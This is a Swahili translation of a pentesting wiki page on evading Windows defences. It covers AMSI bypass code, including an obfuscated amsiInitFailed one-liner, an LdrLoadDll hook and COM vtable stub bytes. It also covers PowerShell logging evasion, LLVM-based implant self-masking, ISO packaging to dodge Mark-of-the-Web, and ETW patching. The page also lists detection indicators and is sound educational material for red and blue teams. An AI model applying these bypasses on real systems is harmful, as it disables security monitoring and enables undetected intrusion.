- **Kukwepa AMSI**

Kwa kuwa AMSI hutekelezwa kwa kupakia DLL ndani ya mchakato wa powershell (pia cscript.exe, wscript.exe, n.k.), inawezekana kuichezea kwa urahisi hata unapoendesha kama mtumiaji asiye na ruhusa za juu. Kwa sababu ya dosari hii katika utekelezaji wa AMSI, watafiti wamegundua njia nyingi za kukwepa uchanganuzi wa AMSI.

**Kusababisha Hitilafu**

Kulazimisha uanzishaji wa AMSI ushindwe (amsiInitFailed) kutasababisha uchanganuzi kutoanzishwa kwa mchakato wa sasa. Jambo hili lilifichuliwa awali na [Matt Graeber](https://twitter.com/mattifestation), na Microsoft imetengeneza sahihi ya kuzuia matumizi yake mapana.

```bash
[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
```

Kilichohitajika tu ni mstari mmoja wa msimbo wa powershell ili kufanya AMSI isitumikike katika mchakato wa sasa wa powershell. Bila shaka, mstari huu umewekewa alama na AMSI yenyewe, kwa hiyo marekebisho fulani yanahitajika ili kutumia mbinu hii.

Huu hapa ni mkakati uliorekebishwa wa kukwepa AMSI niliouchukua kutoka kwenye [Gist ya Github](https://gist.github.com/r00t-3xp10it/a0c6a368769eec3d3255d4814802b5db) hii.

```bash
Try{#Ams1 bypass technic nº 2
      $Xdatabase = 'Utils';$Homedrive = 'si'
      $ComponentDeviceId = "N`onP" + "ubl`ic" -join ''
      $DiskMgr = 'Syst+@.MÂ£nÂ£g' + 'e@+nt.Auto@' + 'Â£tion.A' -join ''
      $fdx = '@ms' + 'Â£InÂ£' + 'tF@Â£' + 'l+d' -Join '';Start-Sleep -Milliseconds 300
      $CleanUp = $DiskMgr.Replace('@','m').Replace('Â£','a').Replace('+','e')
      $Rawdata = $fdx.Replace('@','a').Replace('Â£','i').Replace('+','e')
      $SDcleanup = [Ref].Assembly.GetType(('{0}m{1}{2}' -f $CleanUp,$Homedrive,$Xdatabase))
      $Spotfix = $SDcleanup.GetField($Rawdata,"$ComponentDeviceId,Static")
      $Spotfix.SetValue($null,$true)
   }Catch{Throw $_}
```

Kumbuka kwamba huenda hili litawekewa alama mara tu chapisho hili litakapotolewa, kwa hiyo hupaswi kuchapisha msimbo wowote ikiwa mpango wako ni kubaki bila kugunduliwa.

**Kurekebisha Kumbukumbu**

Mbinu hii iligunduliwa awali na [@RastaMouse](https://twitter.com/_RastaMouse/), na inahusisha kutafuta anwani ya chaguo la kukokotoa la "AmsiScanBuffer" katika amsi.dll (linalohusika na kuchanganua ingizo linalotolewa na mtumiaji) na kulibadilisha kwa maagizo ya kurudisha msimbo wa E_INVALIDARG; kwa njia hii, matokeo ya uchanganuzi halisi yatakuwa 0, ambayo huchukuliwa kuwa matokeo safi.

> [!TIP]
> Tafadhali soma [https://rastamouse.me/memory-patching-amsi-bypass/](https://rastamouse.me/memory-patching-amsi-bypass/) kwa maelezo ya kina zaidi.

Pia kuna mbinu nyingine nyingi zinazotumiwa kukwepa AMSI kwa kutumia PowerShell; angalia [**ukurasa huu**](basic-powershell-for-pentesters/index.html#amsi-bypass) na [**hifadhi hii ya msimbo**](https://github.com/S3cur3Th1sSh1t/Amsi-Bypass-Powershell) ili ujifunze zaidi kuzihusu.

### <span class="translation-source-anchor" id="powershell-scriptblock-smuggling-via-mismatched-ast-nodes"></span>Kuingiza kwa udanganyifu ScriptBlock ya PowerShell kupitia nodi za AST zisizolingana

PowerShell `ScriptBlockAst` inaweza kuunganisha **eneo la chanzo** la bloku moja iliyochanganuliwa na **`EndBlock` inayotekelezeka** ya nyingine.<sup>[[58]](#references)[[59]](#references)</sup> AMSI na Script Block Logging zinaweza kupokea eneo lisilo na madhara huku PowerShell ikikusanya kauli zilizobadilishwa.<sup>[[58]](#references)</sup> Tofauti na viraka vya `amsi.dll` vilivyotajwa hapo juu, hili halibadilishi AMSI.<sup>[[58]](#references)</sup> Kutolingana huku kunahusu bloku ya hati iliyoundwa, si hati zinazofuata katika mchakato huo.<sup>[[58]](#references)</sup>

Mfano ufuatao usio na madhara huunda kutolingana huko na kutekeleza matokeo. Eneo linaonyesha `Hello`; badala yake, bloku ya mwisho iliyonakiliwa hutekeleza `World`.<sup>[[59]](#references)</sup>

```powershell
$shown = [ScriptBlock]::Create("Write-Output 'Hello'").Ast
$run = [ScriptBlock]::Create("Write-Output 'World'").Ast
$ast = [System.Management.Automation.Language.ScriptBlockAst]::new(
    $shown.Extent, $null, $null, $null, $run.EndBlock.Copy(), $null)
$sb = $ast.GetScriptBlock()
& $sb
```

Vijisehemu vya PowerShell vilivyochapishwa huunda `$sb` lakini **haviitekelezi** ; `& $sb` inahitajika ili kuonyesha kutolingana huko katika mfano huu unaojitegemea. Uanzishaji wao wa `System.Net.WebClient` ambao hautumiki si sehemu ya utaratibu wa AST.<sup>[[59]](#references)[[60]](#references)</sup> Script Block Logging inaweza kurekodi maandishi yanayopotosha, lakini ukataji wa kumbukumbu wa moduli bado unaweza kufichua amri zinazotekelezwa.<sup>[[58]](#references)[[60]](#references)</sup> Huu si ukwepaji kamili wa ukataji wa kumbukumbu. [Mfano tofauti wa moduli ya PowerShell na utatuzi wa cmdlet](basic-powershell-for-pentesters/#psmodulepath-and-cmdlet-name-collisions) una masharti ya awali tofauti.

### <span class="translation-source-anchor" id="amsi-com-scan-pointer-redirection-instead-of-amsiscanbuffer-patching"></span>Uelekezaji upya wa kielekezi cha uchanganuzi cha AMSI COM badala ya kuweka kiraka kwenye `AmsiScanBuffer`

Mbinu nyingine ya kukwepa inayohusu mchakato mmoja huacha sehemu ya kuingilia ya `AmsiScanBuffer` bila kuguswa. Katika kipakiaji cha .NET cha biti 64 kilichoripotiwa, kitu cha AMSI COM huundwa kutoka CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec`; `Marshal.GetIUnknownForObject()` hupata kielekezi cha kiolesura, na nafasi yake katika jedwali la vtable kwenye mkato wa `0x18` hutumika kama lengwa la mwito wa uchanganuzi. Kipakiaji huweka kiraka kwenye kielekezi asilia cha `Console.Clear()` kwa kutumia stubu ndogo ya x64, hubadilisha ingizo hilo la vtable kuwa stubu chini ya `VirtualProtect()`, kisha hurejesha ulinzi wa awali wa ukurasa. Upana wa kielekezi wa biti 64 na mpangilio unaotarajiwa wa COM ni masharti ya lazima; huu si mkato wa jumla unaotumika kwa violesura au matoleo holela ya AMSI. Hatua zilizotazamwa awali ni [upakiaji wa faili saidizi ya AppDomainManager iliyosainiwa](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget) na [uondoshaji wa mfululizo wa RESX](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml).<sup>[[51]](#references)</sup>

Baiti za stubu zilizotazamwa ni `41 C7 00 01 00 00 00 33 C0 C3`: huandika **1** kwenye kielekezi cha matokeo katika `r8` na kurudisha **0** katika `eax`. Kwa hivyo, dai lililoripotiwa kwamba matokeo ya uchanganuzi ni `AMSI_RESULT_CLEAN` (0) linachanganya thamani ya mrejesho ya `S_OK` na enum ya matokeo. Katika mpangilio ulioandikwa wa `AMSI_RESULT`, matokeo **1** ni `AMSI_RESULT_NOT_DETECTED`; bado yako chini ya kizingiti cha ugunduzi.<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>Kuzuia AMSI kwa kuzuia kupakiwa kwa amsi.dll (ndoano ya LdrLoadDll)

AMSI huanzishwa tu baada ya `amsi.dll` kupakiwa katika mchakato wa sasa. Mbinu thabiti ya kukwepa inayojitegemea na lugha ni kuweka ndoano ya kiwango cha mtumiaji kwenye `ntdll!LdrLoadDll` ambayo hurudisha hitilafu wakati moduli iliyoombwa ni `amsi.dll`. Kwa hiyo, AMSI haipakii kamwe na hakuna uchanganuzi unaofanyika kwa mchakato huo.<sup>[[23]](#references)</sup>

Muhtasari wa utekelezaji (msimbo bandia wa x64 C/C++):
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
Vidokezo
- Hufanya kazi vivyo hivyo katika PowerShell, WScript/CScript na vipakiaji maalum (chochote ambacho kingepakia AMSI vinginevyo).
- Changanya na kuingiza hati kupitia stdin (`PowerShell.exe -NoProfile -NonInteractive -Command -`) ili kuepuka mabaki marefu ya mstari wa amri.
- Imeonekana ikitumiwa na vipakiaji vinavyoendeshwa kupitia LOLBins (kwa mfano, `regsvr32` ikiita `DllRegisterServer`).

Zana **[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** pia hutengeneza hati ya kukwepa AMSI.
Zana **[https://amsibypass.com/](https://amsibypass.com/)** pia hutengeneza hati ya kukwepa AMSI bila kutambuliwa na saini kwa kutumia vitendaji, vigeu na misemo ya herufi vilivyofafanuliwa na mtumiaji kwa nasibu, na kutumia herufi kubwa na ndogo kwa nasibu katika maneno muhimu ya PowerShell ili kuepuka kutambuliwa na saini.

**Ondoa saini iliyotambuliwa**

Unaweza kutumia zana kama vile **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** na **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** ili kuondoa saini ya AMSI iliyotambuliwa kwenye kumbukumbu ya mchakato wa sasa. Zana hii huchanganua kumbukumbu ya mchakato wa sasa kutafuta saini ya AMSI, kisha huibadilisha kwa maagizo ya NOP, na hivyo kuiondoa kwenye kumbukumbu.

**Bidhaa za AV/EDR zinazotumia AMSI**

Unaweza kupata orodha ya bidhaa za AV/EDR zinazotumia AMSI katika **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)**.

**Tumia toleo la 2 la PowerShell**
Ukitumia toleo la 2 la PowerShell, AMSI haitapakiwa, kwa hivyo unaweza kuendesha hati zako bila kuchanganuliwa na AMSI. Unaweza kufanya hivi:

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="ps-logging"></span>Uwekaji kumbukumbu wa PS

Uwekaji kumbukumbu wa PowerShell ni kipengele kinachokuwezesha kurekodi amri zote za PowerShell zinazotekelezwa kwenye mfumo. Hili linaweza kuwa muhimu kwa ukaguzi na utatuzi wa matatizo, lakini pia linaweza kuwa **tatizo kwa washambuliaji wanaotaka kukwepa ugunduzi**.

Ili kukwepa uwekaji kumbukumbu wa PowerShell, unaweza kutumia mbinu zifuatazo:

- **Zima Unukuzi wa PowerShell na Uwekaji Kumbukumbu wa Moduli**: Unaweza kutumia zana kama vile [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs) kwa madhumuni haya.
- **Tumia toleo la 2 la PowerShell**: Ukitumia toleo la 2 la PowerShell, AMSI haitapakiwa, kwa hivyo unaweza kuendesha hati zako bila kuchanganuliwa na AMSI. Unaweza kufanya hivi: `powershell.exe -version 2`
- **Tumia kipindi cha PowerShell kisichodhibitiwa**: Tumia [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell) kupangisha PowerShell bila kuzindua `powershell.exe` (mbinu inayotumiwa na `powerpick` ya Cobalt Strike). Hii hukwepa vidhibiti vinavyohusishwa mahususi na mchakato wa `powershell.exe`, lakini yenyewe haizimi AMSI, Uwekaji Kumbukumbu wa Vizuizi vya Hati, au ulinzi mwingine wowote wa PowerShell; kiwango cha ulinzi hutegemea mazingira ya utekelezaji na jinsi seva pangishi ilivyotekelezwa.


## <span class="translation-source-anchor" id="obfuscation"></span>Ufichaji

> [!TIP]
> Mbinu kadhaa za ufichaji hutegemea kusimba data, jambo linaloongeza entropia ya faili ya jozi na kurahisisha AV na EDR kuitambua. Kuwa mwangalifu na hili, na ikiwezekana tumia usimbaji fiche kwenye sehemu mahususi tu za msimbo wako ambazo ni nyeti au zinahitaji kufichwa.

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>Kuondoa Ufichaji wa Faili za Jozi za .NET Zilizolindwa na ConfuserEx

Wakati wa kuchanganua programu hasidi inayotumia ConfuserEx 2 (au matoleo yake ya kibiashara), ni kawaida kukumbana na tabaka kadhaa za ulinzi zinazozuia vichanganuzi vya msimbo na mazingira ya majaribio ya sandbox.  Mtiririko wa kazi ulio hapa chini **hurejesha IL inayokaribia kuwa ya awali** , ambayo baadaye inaweza kubadilishwa kuwa C# kwa kutumia zana kama dnSpy au ILSpy.<sup>[[10]](#references)</sup>

1.  Kuondoa ulinzi dhidi ya kuchezea — ConfuserEx husimba kila *mwili wa mbinu* na kuifungua ndani ya kijenzi tuli cha *moduli* (`<Module>.cctor`).  Pia hubadilisha checksum ya PE ili mabadiliko yoyote yasababisha programu ya jozi kuacha kufanya kazi.  Tumia **AntiTamperKiller** kutafuta jedwali za metadata zilizosimbwa, kurejesha funguo za XOR na kuandika upya mkusanyiko safi:
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   Matokeo yana vigezo 6 vya kuzuia kuchezea (`key0-key3`, `nameHash`, `internKey`) vinavyoweza kusaidia unapounda zana yako ya kufungua vifurushi.

2.  Urejeshaji wa alama na mtiririko wa udhibiti — ipatie faili *safi* **de4dot-cex** (toleo lililorekebishwa la de4dot linalotambua ConfuserEx).
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   Bendera:
     • `-p crx` – chagua wasifu wa ConfuserEx 2
     • de4dot itabatilisha ubapa wa mtiririko wa udhibiti, kurejesha nafasi za majina, madarasa na majina ya vigeu ya awali, na kufungua mifuatano ya maandishi thabiti.

3.  Kuondoa miito ya proksi — ConfuserEx hubadilisha miito ya moja kwa moja ya mbinu kwa vifungashio vyepesi (vinavyojulikana pia kama *miito ya proksi*) ili kuzuia zaidi utenganishaji wa msimbo. Iondoe kwa kutumia **ProxyCall-Remover**:
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   Baada ya hatua hii unapaswa kuona API za kawaida za .NET kama vile `Convert.FromBase64String` au `AES.Create()` badala ya vitendaji fiche vya wrapper (`Class8.smethod_10`, …).

4.  Usafishaji wa mikono – endesha faili binary inayotokana na hatua hii katika dnSpy, tafuta mfuatano mkubwa wa Base64 au matumizi ya `RijndaelManaged`/`TripleDESCryptoServiceProvider` ili kupata payload *halisi* . Mara nyingi programu hasidi huihifadhi kama safu ya baiti iliyosimbwa kwa TLV na kuanzishwa ndani ya `<Module>.byte_0`.

Msururu ulio hapo juu hurejesha mtiririko wa utekelezaji **bila** kuhitaji kuendesha sampuli hasidi – jambo linalofaa unapofanya kazi kwenye kituo cha kazi kisicho na muunganisho wa mtandao.

> 🛈 ConfuserEx huunda sifa maalum inayoitwa `ConfusedByAttribute` ambayo inaweza kutumika kama IOC ili kuchuja sampuli kiotomatiki.

#### <span class="translation-source-anchor" id="one-liner"></span>Mstari mmoja wa msimbo
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**: kifichaji msimbo cha C#**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator): Lengo la mradi huu ni kutoa tawi la chanzo-wazi la mkusanyiko wa zana za LLVM [LLVM](http://www.llvm.org/) linaloweza kuimarisha usalama wa programu kupitia [ufichaji wa msimbo](<http://en.wikipedia.org/wiki/Obfuscation_(software)>) na ulinzi dhidi ya kuchezea.
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator): ADVobfuscator inaonyesha jinsi ya kutumia lugha ya `C++11/14` kuzalisha msimbo uliofichwa wakati wa ukompilishaji, bila kutumia zana yoyote ya nje wala kurekebisha kikompilishaji.
- [**obfy**](https://github.com/fritzone/obfy): Huongeza safu ya utendaji uliofichwa inayozalishwa na mfumo wa metaprogramming wa templeti za C++, jambo litakalofanya maisha ya mtu anayetaka kuvunja programu kuwa magumu kidogo.
- [**Alcatraz**](https://github.com/weak1337/Alcatraz): Alcatraz ni kificha-msimbo cha binary cha x64 kinachoweza kuficha faili mbalimbali za PE, zikiwemo: .exe, .dll, .sys
- [**metame**](https://github.com/a0rtega/metame): Metame ni injini rahisi ya msimbo wa kimetamofia kwa faili za utekelezaji za aina yoyote.
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator): ROPfuscator ni mfumo wa ufichaji wa msimbo wa kina kwa lugha zinazotumia LLVM, unaotumia ROP (programming inayolenga kurudi). ROPfuscator huficha programu katika kiwango cha msimbo wa assembly kwa kubadilisha maagizo ya kawaida kuwa minyororo ya ROP, na hivyo kuzuia dhana yetu ya kawaida ya mtiririko wa udhibiti.
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt): Nimcrypt ni kifichaji cha PE ya .NET kilichoandikwa kwa Nim
- [**inceptor**](https://github.com/klezVirus/inceptor): Inceptor inaweza kubadilisha EXE/DLL zilizopo kuwa shellcode na kisha kuzit加载

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>Ujifichaji binafsi wa kila kitendakazi unaosaidiwa na kikompilishaji cha LLVM

Badala ya kuficha implant nzima wakati tu imelala, backend ya LLVM X86 iliyorekebishwa inaweza kuweka XOR kwenye vitendakazi vilivyochaguliwa kila vinapokuwa havitumiki. PoC ya Function Peekaboo huchagua majina yaliyofafanuliwa upya yaliyo na `REG_`, huingiza vipande vya msimbo vya kuingia/kutoka visivyotegemea nafasi kuzunguka msimbo wa mwisho wa mashine, na kutoa kidhibiti kimoja cha pamoja cha kuficha katika `.text`; saini za kiwango cha chanzo na kanuni ya kuita ya Windows x64 hubaki bila kubadilika.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>Mabadiliko ya mtiririko wa udhibiti katika backend

Hili hufanywa baada ya uteuzi wa maagizo na uboreshaji kwa sababu mabadiliko hayo lazima yahusishe **kila maagizo ya kurudi yanayotolewa** na kujua mpangilio halisi wa x86. `MachineFunctionPass` ya kabla ya utoaji hupata `MachineInstr::isReturn()` ya mwisho, huifuta ili njia ya mwisho ipite moja kwa moja hadi epilogue iliyoongezwa, na kubadilisha maagizo ya awali ya kurudi kuwa `JMP_1 handler`. Hifadhi uondoaji wa stack/frame unaozalishwa na kikompilishaji kabla ya kila maagizo ya kurudi; elekeza upya maagizo ya kurudi pekee.<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()` na `emitFunctionBodyEnd()` hutoa vijiti vya kila chaguo za kukokotoa, huku `emitEndOfAsmFile()` ikitoa kishughulikiaji. Alama zinazoshirikiwa kati ya hatua za utoaji huruhusu tawi la utangulizi kulenga sehemu yake ya mwisho inayotolewa baadaye; kwa `je` ya karibu inayotolewa mwenyewe, andika `0F 84` ikifuatiwa na usemi wa MC wa baiti nne `target - address_after_je`. Badala yake, miito na miruko kwenda kwa kishughulikiaji inaweza kutolewa kama vitu vya `MCInst` (`CALL64pcrel32` na `JMP_1`). Pass lazima irudishe `false` kwa chaguo za kukokotoa ambazo hazijachaguliwa ikiwa haikubadilisha chochote; PoC inarudisha `true` kimakosa katika hali hiyo.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>Metadata na uanzishaji kabla ya CRT

PoC huweka ufunguo wa XOR na rekodi za baiti 16 zilizo na kielekezi cha chaguo za kukokotoa kilichohamishwa na kipakiaji pamoja na urefu wa wakati wa utekelezaji ndani ya `.funcmeta`. Ingawa sehemu ya C ni `uint32_t`, kishughulikiaji hufikia QWORD kwenye nafasi ya rekodi ya `+8`, kikitumia urefu na nafasi yake ya kujaza, kisha husonga rekodi kwa `0x10`. Majina ya sehemu za PE hutumia baiti nane pekee, kwa hiyo utafutaji wa wakati wa utekelezaji huona `.funcmet`. Kibadilishaji kiraka cha nje huongeza `.stub` inayoweza kutekelezwa, huhifadhi RVA ya awali ya sehemu ya kuingilia kwenye stub, na kuelekeza upya `AddressOfEntryPoint`; stub ya PIC hupata msingi wa picha kutoka `gs:[0x60]` → `[PEB+0x10]`, hupitia uingizaji wa PE32+ ili kutatua `VirtualProtect` ambayo tayari imeingizwa, na huendeshwa kabla ya CRT.<sup>[[38]](#references)[[39]](#references)</sup>

Uanzishaji huweka thamani ya alama katika `gs:[0xE8]` na kuita kila chaguo za kukokotoa la metadata. Utangulizi wake unaosomeka daima hurekodi mwanzo wa chaguo za kukokotoa katika `gs:[0xF0]`, hutambua alama hiyo, na kuruka mwili ambao bado haujasimbwa. Kisha sehemu ya mwisho hutumia `call handler`; baada ya kishughulikiaji kuhifadhi rejista 13 (`0x68` baiti), anwani ya kurudi katika `[rsp+0x68]` ndiyo mwisho wa chaguo za kukokotoa lililobadilishwa, kwa hiyo `end - start` inaweza kuandikwa kwenye rekodi yake ya metadata. Stub huondoa alama hiyo na kuruka hadi `ImageBase + original_entry_point_RVA` baada ya miili yote kufichwa kwa usimbaji.<sup>[[38]](#references)[[39]](#references)</sup>

Wakati wa mwito wa kawaida, utangulizi huita kishughulikiaji kilekile cha ulinganifu ili kufasiri mwili. Njia ya mwisho huingia kwenye sehemu ya mwisho iliyoongezwa, huku kila urejesho wa awali ukiruka moja kwa moja hadi kwa kishughulikiaji cha pamoja. Sehemu ya kawaida ya mwisho pia hutumia `jmp handler` badala ya `call`, kwa hiyo baada ya kusimba tena, `ret` ya kishughulikiaji hutumia anwani ya kurudi ya mpigaji wa awali na kuhifadhi matokeo ya chaguo za kukokotoa katika `RAX`.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>Mbinu ya kuficha kwa usimbaji na viashiria vya uchanganuzi

Kishughulikiaji hupata rekodi ya sasa, huruka utangulizi usiobadilika unaoonekana (`0x46` baiti katika muundo huu), hubadilisha sehemu iliyobaki kuwa `PAGE_EXECUTE_READWRITE`, hui-XOR baiti moja baada ya nyingine kwa baiti ya chini ya ufunguo, kisha huiweka kuwa `PAGE_EXECUTE_READ`. Kwa hiyo kitanzi hichohicho hufasiri wakati wa kuingia na kusimba wakati wa kila kutoka kwa kawaida.<sup>[[38]](#references)[[39]](#references)</sup>

Viashiria vyenye uzito mkubwa vya muundo huu ni pamoja na:<sup>[[38]](#references)[[39]](#references)</sup>

- sehemu ya kuingilia ndani ya `.stub` inayoweza kutekelezwa na sehemu ya `.funcmet` iliyo na ufunguo pamoja na vielekezi vya `.text` vilivyohamishwa;
- uchanganuzi wa PEB, jedwali la uingizaji, na jedwali la sehemu kabla ya CRT, ukifuatiwa na miito kupitia kila kielekezi cha metadata;
- utangulizi wa PIC wa `call`/`pop` unaofanana na maeneo mengi ya urejesho yaliyoelekezwa upya kwa kishughulikiaji kimoja;
- huandika kwenye `gs:[0xE8]`, `gs:[0xF0]`, na `gs:[0xF8]`, kisha hufuata mabadiliko ya mara kwa mara ya `VirtualProtect` na uandishi wa XOR wa baiti moja moja kwenye kurasa zinazoweza kutekelezwa na zinazoungwa mkono na picha.

Huu ni ukwepaji wa kichanganuzi cha kumbukumbu, si ulinzi wa kriptografia: faili lililobadilishwa bado lina mwili asilia ulio wazi, na kitatuzi kinaweza kusimama kwenye `VirtualProtect` au kitanzi cha XOR na kunasa kazi inayotumika. XOR ya baiti moja, metadata inayosomeka, na mpaka usiobadilika wa `0x46` pia hurahisisha urejeshaji nje ya mtandao.<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> Nafasi za TEB za PoC ni za kila uzi, lakini kurasa za msimbo zilizorekebishwa ni za mchakato mzima. Kwa hiyo, kuingia kwa wakati mmoja au kujirudia kunaweza kugeuza tena maagizo huku mwito mwingine ukiendelea kutekelezwa; vighairi na kutoka kusiko kwa kawaida pia vinaweza kuruka hatua ya kuficha tena. Utekelezaji thabiti lazima usawazishe mabadiliko, urejeshe ulinzi uliorejeshwa kupitia `lpflOldProtect`, uepuke urefu wa stub uliowekwa kwa namba zisizobadilika, ukague njia za `call` na `jmp` zote ili kuhakikisha upangaji wa stack wa x64, na uite `FlushInstructionCache` baada ya kuandika upya baiti zinazoweza kutekelezwa. Microsoft inaweka wazi kuwa mpigaji ndiye mwenye jukumu la kuhakikisha uwiano wa akiba ya maagizo msimbo unaoweza kutekelezwa unapobadilishwa.<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen na MoTW

Huenda umewahi kuona skrini hii unapopakua baadhi ya programu zinazotekelezeka kutoka kwenye intaneti na kuzitekeleza.

Microsoft Defender SmartScreen ni utaratibu wa usalama uliokusudiwa kumlinda mtumiaji wa mwisho dhidi ya kuendesha programu zinazoweza kuwa hasidi.

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

SmartScreen hufanya kazi hasa kwa kutumia mbinu inayotegemea sifa; hiyo inamaanisha kuwa programu zisizopakuliwa mara nyingi zitaanzisha SmartScreen, ambayo humtahadharisha na kumzuia mtumiaji wa mwisho kutekeleza faili (ingawa faili bado linaweza kutekelezwa kwa kubofya Maelezo zaidi -> Endesha hata hivyo).

**MoTW** (Mark of The Web) ni [mkondo mbadala wa data wa NTFS](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>) wenye jina la Zone.Identifier, unaoundwa kiotomatiki faili zinapopakuliwa kutoka kwenye intaneti, pamoja na URL ambako zilipakuliwa.

<figure><img src="../images/image (237).png" alt=""><figcaption><p>Kukagua ADS ya Zone.Identifier ya faili lililopakuliwa kutoka kwenye intaneti.</p></figcaption></figure>

> [!TIP]
> Ni muhimu kutambua kuwa programu zinazotekelezeka zilizotiwa saini kwa cheti cha kutia saini **kinachoaminika** **hazitaanzisha SmartScreen**.

Njia yenye ufanisi mkubwa ya kuzuia mizigo yako kupata Mark of The Web ni kuifungasha ndani ya aina fulani ya kontena kama ISO. Hii hutokea kwa sababu Mark-of-the-Web (MOTW) **haiwezi** kutumika kwenye ujazo **usio wa NTFS** .

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/) ni zana inayofungasha mizigo kwenye makontena ya matokeo ili kukwepa Mark-of-the-Web.

Mfano wa matumizi:

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

Huu hapa ni mfano wa kukwepa SmartScreen kwa kufungasha mizigo ndani ya faili za ISO kwa kutumia [PackMyPayload](https://github.com/mgeeky/PackMyPayload/)

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Event Tracing for Windows (ETW) ni utaratibu wenye nguvu wa kurekodi kumbukumbu katika Windows unaoruhusu programu na vipengele vya mfumo **kurekodi matukio**. Hata hivyo, bidhaa za usalama pia zinaweza kuutumia kufuatilia na kutambua shughuli hasidi.

Sawa na jinsi AMSI inavyozimwa (kukwepwa), inawezekana pia kufanya kazi ya **`EtwEventWrite`** ya mchakato wa nafasi ya mtumiaji irudi mara moja bila kurekodi matukio yoyote. Hili hufanywa kwa kurekebisha kazi hiyo kwenye kumbukumbu ili irudi mara moja, na hivyo kuzima uandishi wa kumbukumbu wa ETW kwa mchakato huo.

Unaweza kupata maelezo zaidi katika **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) na [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)**.<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="c-assembly-reflection"></span>Uakisi wa Assembly ya C#

Kupakia faili za mfumo jozi za C# kwenye kumbukumbu kumejulikana kwa muda mrefu, na bado ni njia bora sana ya kuendesha zana zako za baada ya unyonyaji bila kugunduliwa na AV.

